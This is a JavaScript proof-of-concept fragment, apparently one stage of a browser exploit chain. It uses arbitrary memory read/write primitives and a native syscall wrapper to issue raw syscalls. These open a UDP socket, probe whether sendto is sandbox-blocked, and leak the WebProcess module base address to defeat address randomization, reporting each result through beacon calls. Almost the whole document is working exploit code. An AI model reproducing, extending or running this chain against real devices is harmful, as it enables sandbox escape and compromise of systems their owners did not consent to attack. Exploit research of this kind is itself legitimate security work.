function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

// Frame 4: UDP discriminator + dynlib map opener.
//   socket/sendto/errno_fn  -> is sendto blocked like connect (47)?
//   593(0, struct{size:0x160}) -> WebProcess module record: name +0x008,
//                                 base +0x108 (kernel-supplied, independent
//                                 of the p818 VP-0x324DB28 arithmetic)
//   592(list, 0x40)         -> handle count for the follow-up frames
function poc_run() {
  const FD = 5;

  const sa = malloc(16);
  write16(sa, 2);
  write16(sa + 2, 0x5724);          // 9295 big-endian
  write32(sa + 4, 0x0100007f);
  const msg = malloc(16);
  write_string(msg, "loopprobe");

  const info = malloc(0x200);
  write32(info, 0x160);
  const list = malloc(0x200);

  const plan = [];
  plan.push(poc_syscall(0x61, [2, 2, 0]));
  plan.push(poc_syscall(0x85, [FD, msg, 10, 0, sa, 16]));
  plan.push(poc_call(native_context.targets.errno_fn, []));
  plan.push(poc_syscall(0x251, [0, info]));
  plan.push(poc_syscall(0x250, [list, 0x40]));

  setTimeout(() => {
    try {
      const eidx = 3;               // errno_fn is plan call 2 -> slot index 3
      const ptr = BigInt(stage_view.getUint32(RESULT_OFF + eidx * 8 + 4, true)) * 4294967296n +
        BigInt(stage_view.getUint32(RESULT_OFF + eidx * 8, true));
      const en = read32(Number(ptr));
      beacon('ERRNO', 'sendto-errno=' + en);
      flush_beacons();

      const name = read_string(info + 8, 32);
      const base_lo = read32(info + 0x108);
      const base_hi = read32(info + 0x10c);
      beacon('DL0', 'name=' + name + '|base=0x' + base_hi.toString(16) + base_lo.toString(16).padStart(8, '0'));
      flush_beacons();

      const cnt = read32(list + 4);
      beacon('DLL', 'count=' + cnt);
      flush_beacons();
    } catch (e) {
      beacon('ERR_ERR', String(e));
      flush_beacons();
    }
  }, 2000);

  return plan;
}
